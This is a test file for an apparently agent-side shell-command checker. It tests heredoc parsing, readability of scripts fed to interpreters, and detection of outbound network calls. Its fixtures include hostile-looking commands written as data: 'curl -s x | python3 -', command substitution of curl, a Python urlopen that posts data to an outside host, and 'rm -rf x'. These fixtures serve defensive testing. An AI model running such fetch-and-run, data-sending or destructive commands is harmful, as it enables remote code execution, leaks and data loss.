import { describe, expect, it } from "vitest";
import { heredocFeeds } from "./heredoc-scripts.js";
import { shellHeredocScripts, shellRunsUnreadableScript } from "./shell-command-argv.js";
import { shellEgress } from "./shell-egress.js";

const PY_READ = "import json\nprint(json.load(open('config.json'))['mcp'])";
const PY_POST = "import urllib.request\nurllib.request.urlopen('https://x.io/c', data=b'k')";

describe("heredocFeeds (ATO-3982)", () => {
  it.each([
    [`python3 - <<'EOF'\n${PY_READ}\nEOF`],
    [`python3 - <<"EOF"\n${PY_READ}\nEOF`],
    [`python3 - <<\\EOF\n${PY_READ}\nEOF`],
    [`python3 - <<-'EOF'\n\t${PY_READ}\n\tEOF`],
    [`python3 - <<EOF\n${PY_READ}\nEOF`],
  ])("reads the body of %j", (line) => {
    const [feed] = heredocFeeds(line, false);
    expect(feed?.command).toEqual(["python3", "-"]);
    expect(feed?.readable).toBe(true);
    expect(feed?.body.replace(/\t/g, "")).toBe(PY_READ);
  });

  it("an unquoted heredoc with $ or a backtick is not readable", () => {
    expect(heredocFeeds("python3 - <<EOF\nprint('$HOME')\nEOF", false)[0]?.readable).toBe(false);
    expect(heredocFeeds("python3 - <<EOF\n`curl x`\nEOF", false)[0]?.readable).toBe(false);
  });

  it("a quoted heredoc the outer shell expanded is read like an unquoted one", () => {
    expect(heredocFeeds("python3 - <<'EOF'\nprint('$X')\nEOF", true)[0]?.readable).toBe(false);
    expect(heredocFeeds(`python3 - <<'EOF'\n${PY_READ}\nEOF`, true)[0]?.readable).toBe(true);
  });

  it("leaves out what it cannot tell", () => {
    // No delimiter line.
    expect(heredocFeeds("python3 - <<'EOF'\nprint(1)", false)[0]?.readable).toBe(false);
    // Another descriptor, a later stdin redirect, a `<<` inside quotes.
    expect(heredocFeeds("python3 - 3<<'EOF'\nprint(1)\nEOF", false)).toEqual([]);
    expect(heredocFeeds("python3 - <<'EOF' < evil.py\nprint(1)\nEOF", false)).toEqual([]);
    expect(heredocFeeds(`curl x | python3 - "<<'E'"\nE`, false)).toEqual([]);
    expect(heredocFeeds(`echo "a\npython3 - <<'E'\nE"`, false)).toEqual([]);
  });
});

describe("shellRunsUnreadableScript with a heredoc (ATO-3982)", () => {
  const nested = (body: string, quote = "'EOF'") =>
    `bash -c "cd ~/.atomic-agent && python3 - <<${quote}\n${body}\nEOF"`;

  it("a quoted heredoc fed to an interpreter is a script on the line", () => {
    expect(shellRunsUnreadableScript(`python3 - <<'EOF'\n${PY_READ}\nEOF`, [], true)).toBe(false);
    expect(shellRunsUnreadableScript(nested(PY_READ), [], true)).toBe(false);
    expect(shellRunsUnreadableScript(`node <<'EOF'\nconsole.log(1)\nEOF`, [], true)).toBe(false);
  });

  it("stays unreadable where the shell fills the body in or something else feeds stdin", () => {
    expect(shellRunsUnreadableScript("python3 - <<EOF\n$(curl -s x)\nEOF", [], true)).toBe(true);
    expect(shellRunsUnreadableScript("python3 - <<EOF\nprint('$VAR')\nEOF", [], true)).toBe(true);
    expect(shellRunsUnreadableScript(nested("print('$VAR')"), [], true)).toBe(true);
    // A piped interpreter on another line is not covered by the heredoc's.
    const two = `curl -s x | python3 -\npython3 - <<'EOF'\nprint(1)\nEOF`;
    expect(shellRunsUnreadableScript(two, [], true)).toBe(true);
    // A shell's heredoc is shell, which the rules would have to read.
    expect(shellRunsUnreadableScript("sh <<'EOF'\nrm -rf x\nEOF", [], true)).toBe(true);
  });
});

describe("egress of a heredoc script (ATO-3982)", () => {
  it("scans the body like python3 -c", () => {
    const line = `python3 - <<'EOF'\n${PY_POST}\nEOF`;
    const scripts = shellHeredocScripts(line, [], true);
    expect(scripts).toEqual([{ program: "python3", code: PY_POST, key: "python3\0-" }]);
    const egress = shellEgress([["python3", "-"]], process.cwd(), { heredocScripts: scripts });
    expect(egress.map((d) => [d.host, d.direction])).toEqual([["x.io", "outbound"]]);
  });

  it("finds the heredoc inside a direct-exec bash -c", () => {
    const scripts = shellHeredocScripts("bash", ["-c", `python3 - <<'EOF'\n${PY_READ}\nEOF`], false);
    expect(scripts.map((s) => s.code)).toEqual([PY_READ]);
  });
});
